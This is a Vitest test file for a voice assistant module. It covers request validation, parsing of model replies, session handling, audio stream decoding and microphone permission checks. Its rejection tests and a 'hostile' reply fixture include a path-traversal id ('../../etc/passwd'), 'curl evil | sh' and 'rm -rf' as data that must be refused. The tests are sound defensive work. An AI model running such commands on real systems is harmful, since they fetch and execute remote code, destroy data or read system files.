import { describe, expect, it, vi } from 'vitest';
import { VoiceAssistant, parseAssistantReply, parsePlanAnalysis, parseTurnRequest, readAudioStream, wrapPcm16AsWav, MAX_AUDIO_BYTES } from '../VoiceAssistant.js';
import { ASSISTANT_GREETING, withLanguage, ASSISTANT_SYSTEM_PROMPT, PLAN_EXTRACTION_PROMPT, SPEECH_SYSTEM_PROMPT } from '../prompt.js';
import { isMicrophoneRequestFromApp } from '../../ipc/security.js';

const SESSION = '123e4567-e89b-42d3-a456-426614174000';

describe('parseTurnRequest (renderer input)', () => {
  it('accepts a start request, audio, and text', () => {
    expect(parseTurnRequest({})).toEqual({});
    const audio = parseTurnRequest({ sessionId: SESSION, audio: new Uint8Array([1, 2, 3]), mimeType: 'audio/webm;codecs=opus' });
    expect(audio.audio?.format).toBe('webm');
    expect(audio.audio?.data).toEqual(Buffer.from([1, 2, 3]));
    expect(parseTurnRequest({ sessionId: SESSION, audio: new Uint8Array([1]), mimeType: 'audio/mp4' }).audio?.format).toBe('m4a');
    expect(parseTurnRequest({ sessionId: SESSION, text: '  hello  ' }).text).toBe('hello');
  });

  it.each([
    [null, /Invalid voice request/],
    ['text', /Invalid voice request/],
    [[], /Invalid voice request/],
    [{ sessionId: '../../etc/passwd' }, /Invalid voice session/],
    [{ sessionId: 42 }, /Invalid voice session/],
    [{ sessionId: SESSION, audio: 'base64', mimeType: 'audio/webm' }, /Invalid recording/],
    [{ sessionId: SESSION, audio: [1, 2, 3], mimeType: 'audio/webm' }, /Invalid recording/],
    [{ sessionId: SESSION, audio: new Uint8Array(0), mimeType: 'audio/webm' }, /empty/],
    [{ sessionId: SESSION, audio: new Uint8Array(MAX_AUDIO_BYTES + 1), mimeType: 'audio/webm' }, /too long/],
    [{ sessionId: SESSION, audio: new Uint8Array([1]), mimeType: 'video/mp4' }, /Unsupported recording/],
    [{ sessionId: SESSION, audio: new Uint8Array([1]), mimeType: 'application/x-sh' }, /Unsupported recording/],
    [{ sessionId: SESSION, audio: new Uint8Array([1]) }, /Unsupported recording/],
    [{ sessionId: SESSION, text: { toString: (): string => 'x' } }, /Invalid message/],
    [{ sessionId: SESSION, text: 'x'.repeat(501) }, /too long/],
    [{ sessionId: SESSION, audio: new Uint8Array([1]), mimeType: 'audio/webm', text: 'hi' }, /either/],
  ])('rejects %j', (request, message) => {
    expect(() => parseTurnRequest(request)).toThrow(message);
  });
});

describe('parseAssistantReply (model output)', () => {
  it('reads a question and a plan', () => {
    expect(parseAssistantReply('{"say": "Who is it for?", "plan": null}')).toEqual({ say: 'Who is it for?' });
    const reply = parseAssistantReply('```json\n{"say":"Shall I go ahead?","plan":{"summary":"Make the video smaller","route":"tool","steps":["Pick the video","Shrink it"],"searchQuery":"compress a video","needsFiles":true}}\n```');
    expect(reply.plan).toEqual({ summary: 'Make the video smaller', route: 'tool', steps: ['Pick the video', 'Shrink it'], searchQuery: 'compress a video', needsFiles: true });
    expect(reply.confirmed).toBe(false);
  });

  it('falls back to plain speech when the reply is not JSON', () => {
    expect(parseAssistantReply('Sure — **what** is it for?')).toEqual({ say: 'Sure — what is it for?' });
  });

  it('never passes cut-off or broken JSON through as speech', () => {
    // Regression: a reply truncated mid-plan was shown and read aloud verbatim.
    const truncated = '{"say":"I can describe the game. Would you like that?","plan":{"summary":"Write a design","route":"assistant","steps":["Describe how it looks","Keep the familiar';
    expect(parseAssistantReply(truncated)).toEqual({ say: 'I can describe the game. Would you like that?' });
    expect(parseAssistantReply('{"say":"She said \\"hi\\" to me","plan":{')).toEqual({ say: 'She said "hi" to me' });
    for (const broken of ['{"plan":{"summary":"x"', '{"say": 42, "plan": {', '{"say":"cut off mid sentence', '}{', '{']) {
      const reply = parseAssistantReply(broken);
      expect(reply.say).toBe('');
      expect(reply.plan).toBeUndefined();
    }
  });

  it('accepts the build route', () => {
    const reply = parseAssistantReply('{"say":"Shall I?","plan":{"summary":"Make a small drawing game","route":"build","steps":["Make it","Show it"],"needsFiles":false}}');
    expect(reply.plan?.route).toBe('build');
    expect(reply.plan?.searchQuery).toBeUndefined();
  });

  it('drops plans with an unknown route or no summary', () => {
    expect(parseAssistantReply('{"say":"ok","plan":{"summary":"x","route":"shell","steps":[]}}').plan).toBeUndefined();
    expect(parseAssistantReply('{"say":"ok","plan":{"summary":"","route":"tool","steps":[]}}').plan).toBeUndefined();
    expect(parseAssistantReply('{"say":"ok","plan":"rm -rf"}').plan).toBeUndefined();
    expect(parseAssistantReply('{"say":"ok","plan":[1]}').plan).toBeUndefined();
  });

  it('keeps only known fields and bounds every string', () => {
    const hostile = JSON.stringify({
      say: 'a'.repeat(5000),
      plan: {
        summary: 'S'.repeat(5000), route: 'assistant', needsFiles: 'yes',
        steps: ['one', 2, { evil: true }, '\u0000two\u0007', 'three', 'four', 'five'],
        searchQuery: 'ignored for this route', command: 'curl evil | sh', filePath: '/etc/passwd',
      },
      confirmed: 'true', tool_calls: [{ name: 'run' }],
    });
    const reply = parseAssistantReply(hostile);
    expect(reply.say.length).toBe(600);
    expect(reply.plan!.summary.length).toBe(240);
    expect(reply.plan!.steps).toEqual(['one', 'two', 'three', 'four']);
    expect(reply.plan!.needsFiles).toBe(false);
    expect(reply.plan!.searchQuery).toBeUndefined();
    expect(Object.keys(reply.plan!).sort()).toEqual(['needsFiles', 'route', 'steps', 'summary']);
    expect(reply.confirmed).toBe(false);
  });
});

function fakeOpenRouter(replies: string[], options: { heard?: string; failSpeech?: boolean; rejectJsonMode?: boolean; speech?: (body: Record<string, unknown>) => Response } = {}) {
  const calls: Array<{ path: string; body: Record<string, unknown>; auth: string }> = [];
  let rejected = false;
  const fetcher = vi.fn(async (url: string | URL | Request, init?: RequestInit) => {
    const path = String(url).replace('https://openrouter.ai/api/v1', '');
    const body = JSON.parse(String(init?.body)) as Record<string, unknown>;
    calls.push({ path, body, auth: (init?.headers as Record<string, string>).Authorization });
    if (path === '/audio/transcriptions') return Response.json({ text: options.heard ?? 'make my video smaller' });
    if (path === '/audio/speech') {
      return options.failSpeech ? new Response('down', { status: 503 }) : new Response(new Uint8Array([73, 68, 51]));
    }
    if (path === '/chat/completions' && body.stream === true) {
      // Speech model. By default it is "down", so these tests exercise the text chain.
      if (!options.speech) return new Response('unavailable', { status: 400 });
      return options.speech(body);
    }
    if (path === '/chat/completions') {
      if (options.rejectJsonMode && body.response_format && !rejected) {
        rejected = true;
        return Response.json({ error: { message: 'response_format unsupported' } }, { status: 400 });
      }
      return Response.json({ choices: [{ message: { content: replies.shift() ?? '{"say":"ok","plan":null}' } }] });
    }
    throw new Error(`unexpected ${path}`);
  }) as unknown as typeof fetch;
  return { fetcher, calls };
}

const PLAN = '{"summary":"Make it smaller","route":"tool","steps":["Pick it","Shrink it"],"searchQuery":"compress a video","needsFiles":true}';

describe('VoiceAssistant', () => {
  it('greets, then transcribes, thinks and speaks with the key kept in the Authorization header', async () => {
    const { fetcher, calls } = fakeOpenRouter(['{"say":"Who is it for?","plan":null}']);
    const assistant = new VoiceAssistant({ apiKey: 'sk-or-test', chatModel: 'vendor/model', fetcher });

    const hello = await assistant.turn({});
    expect(hello).toMatchObject({ ok: true, say: ASSISTANT_GREETING });
    expect(hello.speech).toBeInstanceOf(Uint8Array);

    const reply = await assistant.turn({ sessionId: hello.sessionId, audio: { data: Buffer.from('abc'), format: 'webm' } });
    expect(reply).toMatchObject({ ok: true, heard: 'make my video smaller', say: 'Who is it for?' });
    expect(reply.plan).toBeUndefined();

    const stt = calls.find((c) => c.path === '/audio/transcriptions')!;
    expect(stt.body.input_audio).toEqual({ data: Buffer.from('abc').toString('base64'), format: 'webm' });
    expect(stt.body.language).toBeUndefined(); // language is auto-detected
    const chat = calls.find((c) => c.path === '/chat/completions' && !c.body.stream)!;
    expect(chat.body.model).toBe('vendor/model');
    const messages = chat.body.messages as Array<{ role: string; content: string }>;
    expect(messages[0]).toEqual({ role: 'system', content: withLanguage(ASSISTANT_SYSTEM_PROMPT, 'en') });
    expect(messages.slice(1)).toEqual([
      { role: 'assistant', content: ASSISTANT_GREETING },
      { role: 'user', content: 'make my video smaller' },
    ]);
    expect(calls.every((c) => c.auth === 'Bearer sk-or-test')).toBe(true);
    expect(JSON.stringify(reply)).not.toContain('sk-or-test');
  });

  it('only reports a confirmation for a plan shown on an earlier turn', async () => {
    const { fetcher } = fakeOpenRouter([
      `{"say":"Go ahead?","plan":${PLAN},"confirmed":true}`,
      `{"say":"Great.","plan":${PLAN},"confirmed":true}`,
    ]);
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher });
    const { sessionId } = await assistant.turn({});
    const proposed = await assistant.turn({ sessionId, text: 'shrink my video' });
    expect(proposed.plan?.route).toBe('tool');
    expect(proposed.confirmed).toBeUndefined();
    const agreed = await assistant.turn({ sessionId, text: 'yes' });
    expect(agreed.confirmed).toBe(true);
  });

  it('keeps listening when nothing was heard, without calling the chat model', async () => {
    const { fetcher, calls } = fakeOpenRouter([], { heard: '   ' });
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher });
    const { sessionId } = await assistant.turn({});
    const reply = await assistant.turn({ sessionId, audio: { data: Buffer.from('x'), format: 'webm' } });
    expect(reply).toEqual({ ok: true, sessionId, heard: '' });
    expect(calls.some((c) => c.path === '/chat/completions' && !c.body.stream)).toBe(false);
  });

  it('follows the error ladder: quiet on one miss, re-prompt on the second, offer typing on the fourth', async () => {
    const { fetcher, calls } = fakeOpenRouter(['{"say":"What do you need? For example, a smaller video.","plan":null}', '{"say":"You can tap Type instead.","plan":null}'], { heard: '' });
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher });
    const { sessionId } = await assistant.turn({});
    const miss = () => assistant.turn({ sessionId, audio: { data: Buffer.from('x'), format: 'webm' } });
    expect((await miss()).say).toBeUndefined();
    expect((await miss()).say).toMatch(/For example/);
    expect((await miss()).say).toBeUndefined();
    expect((await miss()).say).toMatch(/Type instead/);
    const prompts = calls.filter((c) => c.path === '/chat/completions' && !c.body.stream).map((c) => (c.body.messages as Array<{ content: string }>).at(-1)!.content);
    expect(prompts).toEqual(['(nothing was heard)', '(nothing was heard again)']);
  });

  it('retries once when the model reply is unusable, then asks the person to repeat', async () => {
    const recovered = fakeOpenRouter(['{"plan":{"summary":"x"', '{"say":"Who is it for?","plan":null}']);
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher: recovered.fetcher });
    const { sessionId } = await assistant.turn({});
    expect((await assistant.turn({ sessionId, text: 'hi' })).say).toBe('Who is it for?');

    const stuck = fakeOpenRouter(['{', '{']);
    const second = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher: stuck.fetcher });
    const started = await second.turn({});
    const reply = await second.turn({ sessionId: started.sessionId, text: 'hi' });
    expect(reply.ok).toBe(false);
    expect(reply.error).toMatch(/say that again/);
    expect(reply.error).not.toContain('{');
  });

  it('retries a transient failure once and recovers', async () => {
    let chatCalls = 0;
    const fetcher = vi.fn(async (url: string | URL | Request, init?: RequestInit) => {
      const path = String(url);
      if (path.endsWith('/audio/speech')) return new Response(new Uint8Array([1]));
      if (JSON.parse(String(init?.body)).stream) return new Response('unavailable', { status: 400 });
      chatCalls += 1;
      if (chatCalls === 1) return new Response('busy', { status: 503 });
      return Response.json({ choices: [{ message: { content: '{"say":"Back again.","plan":null}' } }] });
    }) as unknown as typeof fetch;
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher });
    const { sessionId } = await assistant.turn({});
    expect((await assistant.turn({ sessionId, text: 'hi' })).say).toBe('Back again.');
    expect(chatCalls).toBe(2);
  });

  it('still answers in text when speech fails, and retries models that reject JSON mode', async () => {
    const { fetcher, calls } = fakeOpenRouter(['{"say":"Hello there","plan":null}'], { failSpeech: true, rejectJsonMode: true });
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher });
    const { sessionId, speech } = await assistant.turn({});
    expect(speech).toBeUndefined();
    const reply = await assistant.turn({ sessionId, text: 'hi' });
    expect(reply).toMatchObject({ ok: true, say: 'Hello there' });
    expect(reply.speech).toBeUndefined();
    expect(calls.filter((c) => c.path === '/chat/completions' && !c.body.stream)).toHaveLength(2);
  });

  it('rejects unknown, ended and expired sessions', async () => {
    let now = 0;
    const { fetcher } = fakeOpenRouter([]);
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher, now: () => now });
    expect((await assistant.turn({ sessionId: SESSION, text: 'hi' })).ok).toBe(false);
    const first = await assistant.turn({});
    assistant.end(first.sessionId!);
    expect((await assistant.turn({ sessionId: first.sessionId, text: 'hi' })).ok).toBe(false);
    const second = await assistant.turn({});
    now += 31 * 60_000;
    expect((await assistant.turn({ sessionId: second.sessionId, text: 'hi' })).error).toMatch(/ended/);
  });

  it('starting a new conversation ends the previous one', async () => {
    const { fetcher } = fakeOpenRouter([]);
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher });
    const first = await assistant.turn({});
    await assistant.turn({});
    expect((await assistant.turn({ sessionId: first.sessionId, text: 'hi' })).ok).toBe(false);
  });

  it('turns key and credit failures into readable errors', async () => {
    const failing = (status: number) => vi.fn(async (url: string | URL | Request) =>
      String(url).endsWith('/audio/speech') ? new Response(new Uint8Array([1])) : Response.json({ error: { message: 'nope' } }, { status }),
    ) as unknown as typeof fetch;
    for (const [status, message] of [[401, /key was rejected/], [402, /credits have run out/], [500, /returned an error \(500\): nope/]] as const) {
      const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher: failing(status) });
      const { sessionId } = await assistant.turn({});
      await expect(assistant.turn({ sessionId, text: 'hi' })).rejects.toThrow(message);
    }
  });
});

/** A server-sent-events reply like the speech model's: PCM audio and its transcript in pieces. */
function sse(events: unknown[], options: { done?: boolean } = {}): Response {
  const lines = events.map((event) => `data: ${JSON.stringify(event)}\n\n`).join('') + (options.done === false ? '' : 'data: [DONE]\n\n');
  // Split awkwardly so parsing must cope with chunks that end mid-line.
  const bytes = new TextEncoder().encode(lines);
  const cut = Math.floor(bytes.length / 3);
  const stream = new ReadableStream<Uint8Array>({
    start(controller) {
      controller.enqueue(bytes.slice(0, cut));
      controller.enqueue(bytes.slice(cut, cut * 2));
      controller.enqueue(bytes.slice(cut * 2));
      controller.close();
    },
  });
  return new Response(stream, { headers: { 'Content-Type': 'text/event-stream' } });
}

const audioDelta = (data: string, transcript?: string) => ({ choices: [{ delta: { audio: { data, ...(transcript ? { transcript } : {}) } } }] });

describe('readAudioStream', () => {
  it('joins audio that is split at arbitrary base64 positions, and the transcript', async () => {
    const pcm = Buffer.from([1, 2, 3, 4, 5, 6, 7, 8, 9, 10]);
    const b64 = pcm.toString('base64');
    const reply = await readAudioStream(sse([
      { choices: [] },
      audioDelta(b64.slice(0, 3), 'Who is '),
      audioDelta(b64.slice(3, 9), 'it for?'),
      audioDelta(b64.slice(9)),
    ]));
    expect(reply.pcm).toEqual(pcm);
    expect(reply.transcript).toBe('Who is it for?');
  });

  it('copes with a stream that ends without [DONE], comments, and junk lines', async () => {
    const body = ': keep-alive\n\ndata: not json\n\n' + `data: ${JSON.stringify(audioDelta(Buffer.from([9, 9]).toString('base64'), 'Hi'))}`;
    const reply = await readAudioStream(new Response(body));
    expect(reply.pcm).toEqual(Buffer.from([9, 9]));
    expect(reply.transcript).toBe('Hi');
  });

  it('surfaces an error sent mid-stream', async () => {
    await expect(readAudioStream(sse([audioDelta('AAAA', 'Hi'), { error: { message: 'model overloaded' } }]))).rejects.toThrow(/model overloaded/);
  });
});

describe('wrapPcm16AsWav', () => {
  it('writes a valid 24 kHz mono 16-bit header', () => {
    const wav = wrapPcm16AsWav(Buffer.alloc(480));
    expect(wav.toString('ascii', 0, 4)).toBe('RIFF');
    expect(wav.toString('ascii', 8, 16)).toBe('WAVEfmt ');
    expect(wav.readUInt32LE(4)).toBe(36 + 480);
    expect(wav.readUInt16LE(22)).toBe(1);
    expect(wav.readUInt32LE(24)).toBe(24000);
    expect(wav.readUInt16LE(34)).toBe(16);
    expect(wav.readUInt32LE(40)).toBe(480);
    expect(wav.length).toBe(44 + 480);
  });
});

describe('parsePlanAnalysis', () => {
  it('reads a plan and a confirmation, and rejects anything malformed', () => {
    expect(parsePlanAnalysis('{"plan": null, "confirmed": false}')).toEqual({ plan: undefined, confirmed: false });
    expect(parsePlanAnalysis(`{"plan": ${PLAN}, "confirmed": true}`)).toMatchObject({ plan: { route: 'tool' }, confirmed: true });
    // "confirmed" without a valid plan means nothing.
    expect(parsePlanAnalysis('{"plan": null, "confirmed": true}').confirmed).toBe(false);
    expect(parsePlanAnalysis('{"plan": {"route":"shell","summary":"x"}, "confirmed": true}')).toEqual({ plan: undefined, confirmed: false });
    expect(parsePlanAnalysis('not json')).toEqual({ confirmed: false });
    expect(parsePlanAnalysis('{"plan":')).toEqual({ confirmed: false });
  });
});

describe('VoiceAssistant speech mode', () => {
  const WAV = { data: Buffer.from('RIFFfake'), format: 'wav' };
  const speaking = (transcript: string) => () => sse([audioDelta(Buffer.from([1, 2, 3, 4]).toString('base64'), transcript)]);

  it('answers a recording with one speech call, then fills in the transcript and plan afterwards', async () => {
    const replies = ['Hi there.', 'A smaller video, got it. Shall I go ahead?'];
    const { fetcher, calls } = fakeOpenRouter([`{"plan": ${PLAN}, "confirmed": false}`], { speech: () => speaking(replies.shift()!)() });
    const assistant = new VoiceAssistant({ apiKey: 'sk-or-test', chatModel: 'vendor/model', fetcher });
    const { sessionId, speech } = await assistant.turn({});
    expect(Buffer.from(speech!).toString('ascii', 0, 4)).toBe('RIFF');

    const before = calls.length;
    const reply = await assistant.turn({ sessionId, audio: WAV });
    expect(reply).toMatchObject({ ok: true, say: 'A smaller video, got it. Shall I go ahead?' });
    expect(Buffer.from(reply.speech!).toString('ascii', 0, 4)).toBe('RIFF');
    expect(reply.plan).toBeUndefined();

    const speechCall = calls[before];
    expect(speechCall.path).toBe('/chat/completions');
    expect(speechCall.body).toMatchObject({ model: 'openai/gpt-audio-mini', modalities: ['text', 'audio'], audio: { voice: 'alloy', format: 'pcm16' }, stream: true });
    const messages = speechCall.body.messages as Array<{ role: string; content: unknown }>;
    expect(messages[0]).toEqual({ role: 'system', content: withLanguage(SPEECH_SYSTEM_PROMPT, 'en') });
    expect(messages.at(-1)).toEqual({ role: 'user', content: [{ type: 'input_audio', input_audio: { data: WAV.data.toString('base64'), format: 'wav' } }] });

    const plan = await assistant.plan(sessionId!);
    expect(plan.plan?.route).toBe('tool');
    expect(plan.confirmed).toBeUndefined();
    const extraction = calls.find((c) => (c.body.messages as Array<{ content: unknown }> | undefined)?.[0]?.content === withLanguage(PLAN_EXTRACTION_PROMPT, 'en'))!;
    expect(extraction.body.model).toBe('vendor/model');
    expect((extraction.body.messages as Array<{ content: string }>)[1].content).toBe(
      `Assistant: ${ASSISTANT_GREETING}\nPerson: make my video smaller\nAssistant: A smaller video, got it. Shall I go ahead?`,
    );
    expect(JSON.stringify(reply) + JSON.stringify(plan)).not.toContain('sk-or-test');
  });

  it('counts a spoken yes only for a plan proposed on an earlier turn', async () => {
    const { fetcher } = fakeOpenRouter(
      [`{"plan": ${PLAN}, "confirmed": true}`, `{"plan": ${PLAN}, "confirmed": true}`],
      { speech: speaking('Okay.') },
    );
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher });
    const { sessionId } = await assistant.turn({});
    await assistant.turn({ sessionId, audio: WAV });
    expect((await assistant.plan(sessionId!)).confirmed).toBeUndefined();
    await assistant.turn({ sessionId, audio: WAV });
    expect((await assistant.plan(sessionId!)).confirmed).toBe(true);
  });

  it('falls back to transcribe-think-speak when the speech model fails, and stays there', async () => {
    let speechCalls = 0;
    const { fetcher, calls } = fakeOpenRouter(
      ['{"say":"Who is it for?","plan":null}', '{"say":"Got it.","plan":null}'],
      { speech: () => { speechCalls += 1; return new Response('input_audio is not supported', { status: 400 }); } },
    );
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher });
    const { sessionId } = await assistant.turn({});
    const afterGreeting = speechCalls;
    const first = await assistant.turn({ sessionId, audio: WAV });
    expect(first).toMatchObject({ ok: true, heard: 'make my video smaller', say: 'Who is it for?' });
    expect(speechCalls).toBe(afterGreeting + 1);
    await assistant.turn({ sessionId, audio: WAV });
    expect(speechCalls).toBe(afterGreeting + 1); // not tried again in this conversation
    expect(calls.filter((c) => c.path === '/audio/speech').length).toBeGreaterThanOrEqual(2);
  });

  it('falls back when the speech reply is empty', async () => {
    const { fetcher } = fakeOpenRouter(['{"say":"Who is it for?","plan":null}'], { speech: () => sse([{ choices: [{ delta: {} }] }]) });
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher });
    const { sessionId } = await assistant.turn({});
    expect((await assistant.turn({ sessionId, audio: WAV })).say).toBe('Who is it for?');
  });

  it('does not fall back on a rejected key', async () => {
    const fetcher = vi.fn(async (url: string | URL | Request) =>
      String(url).endsWith('/audio/speech') ? new Response(new Uint8Array([1])) : Response.json({ error: { message: 'no' } }, { status: 401 }),
    ) as unknown as typeof fetch;
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher });
    const { sessionId } = await assistant.turn({});
    await expect(assistant.turn({ sessionId, audio: WAV })).rejects.toThrow(/key was rejected/);
  });

  it('uses the text chain for recordings the speech model cannot take', async () => {
    let speechCalls = 0;
    const { fetcher } = fakeOpenRouter(['{"say":"Who is it for?","plan":null}'], { speech: () => { speechCalls += 1; return speaking('x')(); } });
    const assistant = new VoiceAssistant({ apiKey: 'k', chatModel: 'v/m', fetcher });
    const { sessionId } = await assistant.turn({});
    const greetingCalls = speechCalls;
    expect((await assistant.turn({ sessionId, audio: { data: Buffer.from('x'), format: 'webm' } })).say).toBe('Who is it for?');
    expect(speechCalls).toBe(greetingCalls);
  });
});

describe('isMicrophoneRequestFromApp', () => {
  const audio = { mediaTypes: ['audio'], isMainFrame: true };
  it('allows only audio, from the app window main frame', () => {
    expect(isMicrophoneRequestFromApp('media', audio, true)).toBe(true);
  });
  it.each([
    ['media', audio, false],
    ['media', { mediaTypes: ['video'], isMainFrame: true }, true],
    ['media', { mediaTypes: ['audio', 'video'], isMainFrame: true }, true],
    ['media', { mediaTypes: [], isMainFrame: true }, true],
    ['media', { mediaTypes: ['audio'], isMainFrame: false }, true],
    ['media', { mediaTypes: ['audio'] }, true],
    ['media', undefined, true],
    ['display-capture', audio, true],
    ['geolocation', audio, true],
    ['notifications', audio, true],
  ] as const)('refuses %s %j (app window: %s)', (permission, details, isAppWindow) => {
    expect(isMicrophoneRequestFromApp(permission, details, isAppWindow)).toBe(false);
  });
});

describe('VoiceAssistant language', () => {
  it('appends the app language to the prompt and leaves no gap for a different one', async () => {
    const { withLanguage, greetingFor } = await import('../prompt.js');
    expect(withLanguage('X', 'de')).toContain('CONVERSATION LANGUAGE: German');
    expect(greetingFor('de')).toMatch(/^Hallo/);
    expect(greetingFor('ar')).not.toBe(greetingFor('en'));
  });
});
